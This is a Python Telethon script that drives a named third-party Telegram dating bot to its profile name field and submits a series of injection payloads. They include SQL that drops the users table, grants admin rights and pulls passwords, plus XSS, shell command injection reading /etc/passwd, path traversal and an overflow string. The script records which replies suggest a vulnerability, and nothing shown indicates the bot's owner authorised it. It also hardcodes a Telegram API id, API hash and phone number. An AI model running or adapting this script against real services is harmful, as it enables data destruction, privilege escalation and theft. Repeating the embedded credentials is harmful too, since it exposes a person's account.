from telethon.sync import TelegramClient
from telethon import events
from telethon.tl.functions.messages import GetBotCallbackAnswerRequest
from telethon.tl.types import ReplyInlineMarkup, ReplyKeyboardMarkup
import asyncio
import json
import datetime
import os

# Your Telegram API credentials
api_id = '26820411'
api_hash = '7ab2a27ee2dffabd2057da40051a94ed'
phone = '+375445934512'

# The username of the target bot
# bot_username = '@RuletkaRuRobot'
bot_username = '@blurrr_dating_bot'

client = TelegramClient('session_name', api_id, api_hash)

# Полезные нагрузки для инъекций
injection_payloads = [
    # SQL инъекции
    {"payload": "1'; DROP TABLE users; --", "type": "sql", "category": "destructive"},
    {"payload": "1' OR '1'='1", "type": "sql", "category": "authentication_bypass"},
    {"payload": "1'; UPDATE users SET is_admin=1 WHERE id=1; --", "type": "sql", "category": "privilege_escalation"},
    {"payload": "1'; SELECT pg_sleep(5); --", "type": "sql", "category": "time_based"},
    {"payload": "1' UNION SELECT username, password FROM users; --", "type": "sql", "category": "data_extraction"},
    
    # XSS инъекции
    {"payload": "<script>alert('XSS')</script>", "type": "xss", "category": "reflected"},
    {"payload": "javascript:alert('XSS')", "type": "xss", "category": "javascript"},
    {"payload": "\"><script>alert('XSS')</script>", "type": "xss", "category": "dom"},
    
    # Command инъекции
    {"payload": "test; ls -la", "type": "command", "category": "linux"},
    {"payload": "test | cat /etc/passwd", "type": "command", "category": "linux"},
    {"payload": "test && whoami", "type": "command", "category": "linux"},
    
    # Path traversal
    {"payload": "../../../etc/passwd", "type": "path_traversal", "category": "linux"},
    {"payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "type": "path_traversal", "category": "windows"},
    
    # Special characters
    {"payload": "'\"\\\0\n\r\t", "type": "special_chars", "category": "input_validation"},
    {"payload": "%00%0a%0d", "type": "special_chars", "category": "encoding"},
    
    # Buffer overflow attempt
    {"payload": "A" * 1000, "type": "buffer_overflow", "category": "dos"}
]

# Структура для хранения результатов
test_results = {
    "target_bot": bot_username,
    "test_start_time": None,
    "test_end_time": None,
    "total_payloads": len(injection_payloads),
    "executed_payloads": 0,
    "vulnerabilities_found": 0,
    "successful_name_changes": 0,
    "test_cycles": 0,
    "payloads": []
}

async def save_results():
    """Сохраняет результаты тестирования в JSON файл"""
    test_results["test_end_time"] = datetime.datetime.now().isoformat()
    test_results["executed_payloads"] = len([p for p in test_results["payloads"] if p["executed"]])
    test_results["vulnerabilities_found"] = len([p for p in test_results["payloads"] if p.get("vulnerability_found", False)])
    test_results["successful_name_changes"] = len([p for p in test_results["payloads"] if p.get("name_change_successful", False)])
    
    filename = f"bot_test_results_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    
    with open(filename, 'w', encoding='utf-8') as f:
        json.dump(test_results, f, ensure_ascii=False, indent=2)
    
    print(f"[+] Результаты сохранены в файл: {filename}")
    return filename

async def wait_for_bot_response(timeout=5):
    """Ждет ответа от бота"""
    print(f"[+] Жду ответ от бота ({timeout}сек)...")
    await asyncio.sleep(timeout)

async def find_and_press_button(message, button_text):
    """Находит и нажимает кнопку в сообщении"""
    if not message or not hasattr(message, 'reply_markup'):
        return False
    
    for row in message.reply_markup.rows:
        for button in row.buttons:
            if button.text == button_text:
                print(f"[+] Найдена кнопка '{button_text}', нажимаю...")
                try:
                    if isinstance(message.reply_markup, ReplyInlineMarkup):
                        await client(GetBotCallbackAnswerRequest(
                            peer=bot_username,
                            msg_id=message.id,
                            data=button.data
                        ))
                    else:
                        await client.send_message(bot_username, button.text)
                    print(f"[+] Кнопка '{button_text}' нажата")
                    return True
                except Exception as e:
                    print(f"[-] Ошибка при нажатии: {e}")
                    return False
    return False

async def navigate_to_name_field():
    """Навигация до поля ввода имени"""
    print("[=== НАЧАЛО НАВИГАЦИИ ===]")
    
    await client.send_message(bot_username, '/profile')
    await wait_for_bot_response(3)
    
    async for message in client.iter_messages(bot_username, limit=3):
        if hasattr(message, 'reply_markup') and message.reply_markup:
            edit_buttons = ["🔧редактировать", "Edit", "Редактировать", "Настройки", "Settings"]
            for button_text in edit_buttons:
                if await find_and_press_button(message, button_text):
                    await wait_for_bot_response(3)
                    break
            else:
                print("[-] Не найдена кнопка редактирования")
                return False
            break
    
    async for message in client.iter_messages(bot_username, limit=3):
        if hasattr(message, 'reply_markup') and message.reply_markup:
            name_buttons = ["✏️ Описание", "Name", "Username", "Никнейм", "Nickname"]
            for button_text in name_buttons:
                if await find_and_press_button(message, button_text):
                    await wait_for_bot_response(2)
                    return True
            else:
                print("[-] Не найдена кнопка имени")
                return False
    
    return False

async def check_name_change_success(response_text, payload):
    """Проверяет успешное изменение имени"""
    success_phrases = ["Описание изменено", "name changed to", "username set to", "изменено на", "установлено на"]
    response_lower = response_text.lower()
    
    for phrase in success_phrases:
        if phrase in response_lower and payload.lower() in response_lower:
            return True
    return False

async def check_vulnerability(response_text, payload_obj):
    """Проверяет признаки уязвимости в ответе"""
    response_lower = response_text.lower()
    vulnerability_indicators = {
        "sql": ["error", "sql", "syntax", "exception", "ошибка", "mysql", "postgresql"],
        "time_based": ["timeout", "таймаут", "slow", "медленно"],
        "xss": ["<script>", "javascript:", "alert("],
        "command": ["command", "команда", "exec", "выполнить"],
        "path_traversal": ["path", "путь", "file", "файл"]
    }
    
    indicators = vulnerability_indicators.get(payload_obj["type"], [])
    for indicator in indicators:
        if indicator in response_lower:
            return True
    
    # Дополнительные проверки для time-based
    if payload_obj["type"] == "sql" and "sleep" in payload_obj["payload"].lower():
        if any(word in response_lower for word in vulnerability_indicators["time_based"]):
            return True
    
    return False

async def perform_injections(start_index=0):
    """Выполняет инъекции и сохраняет результаты"""
    current_index = start_index
    injection_interrupted = False
    
    while current_index < len(injection_payloads) and not injection_interrupted:
        payload_obj = injection_payloads[current_index]
        payload = payload_obj["payload"]
        
        print(f"[+] Инъекция {current_index + 1}/{len(injection_payloads)}: {payload[:50]}...")
        
        # Записываем информацию о payload
        payload_result = {
            "index": current_index,
            "payload": payload,
            "type": payload_obj["type"],
            "category": payload_obj["category"],
            "executed": True,
            "timestamp": datetime.datetime.now().isoformat(),
            "response": None,
            "name_change_successful": False,
            "vulnerability_found": False,
            "vulnerability_type": None
        }
        
        await client.send_message(bot_username, payload)
        await wait_for_bot_response(3)
        
        last_response = None
        async for message in client.iter_messages(bot_username, limit=2):
            if not message.out:
                last_response = message.text
                break
        
        if last_response:
            payload_result["response"] = last_response[:500]  # Сохраняем первые 500 символов
            
            # Проверяем успешное изменение имени
            if await check_name_change_success(last_response, payload):
                payload_result["name_change_successful"] = True
                print("[!] Обнаружено успешное изменение имени! Прерываем инъекции.")
                injection_interrupted = True
            
            # Проверяем уязвимости
            if await check_vulnerability(last_response, payload_obj):
                payload_result["vulnerability_found"] = True
                payload_result["vulnerability_type"] = payload_obj["type"]
                print(f"[!] ВОЗМОЖНА УЯЗВИМОСТЬ типа {payload_obj['type']}!")
        
        # Сохраняем результат payload
        test_results["payloads"].append(payload_result)
        current_index += 1
        await asyncio.sleep(2)
    
    return current_index

async def main():
    test_results["test_start_time"] = datetime.datetime.now().isoformat()
    
    await client.start(phone)
    print("[+] Клиент запущен. Начинаем автоматическое тестирование...")
    
    current_injection_index = 0
    test_cycle = 1
    
    while current_injection_index < len(injection_payloads):
        print(f"\n[=== ЦИКЛ ТЕСТИРОВАНИЯ {test_cycle} ===]")
        test_results["test_cycles"] = test_cycle
        
        success = await navigate_to_name_field()
        if not success:
            print("[-] Не удалось добраться до поля имени. Завершаем.")
            break
        
        new_index = await perform_injections(current_injection_index)
        
        if new_index > current_injection_index:
            current_injection_index = new_index
            test_cycle += 1
            print(f"[+] Перезапускаем навигацию для следующей инъекции (#{current_injection_index + 1})")
        else:
            break
        
        if current_injection_index < len(injection_payloads):
            await asyncio.sleep(3)
    
    # Сохраняем результаты
    results_file = await save_results()
    
    print(f"\n[=== ТЕСТИРОВАНИЕ ЗАВЕРШЕНО ===]")
    print(f"[+] Файл с результатами: {results_file}")
    print(f"[+] Выполнено инъекций: {test_results['executed_payloads']}/{test_results['total_payloads']}")
    print(f"[+] Найдено уязвимостей: {test_results['vulnerabilities_found']}")
    print(f"[+] Успешных изменений имени: {test_results['successful_name_changes']}")
    print(f"[+] Количество циклов: {test_results['test_cycles']}")

# Запускаем
with client:
    client.loop.run_until_complete(main())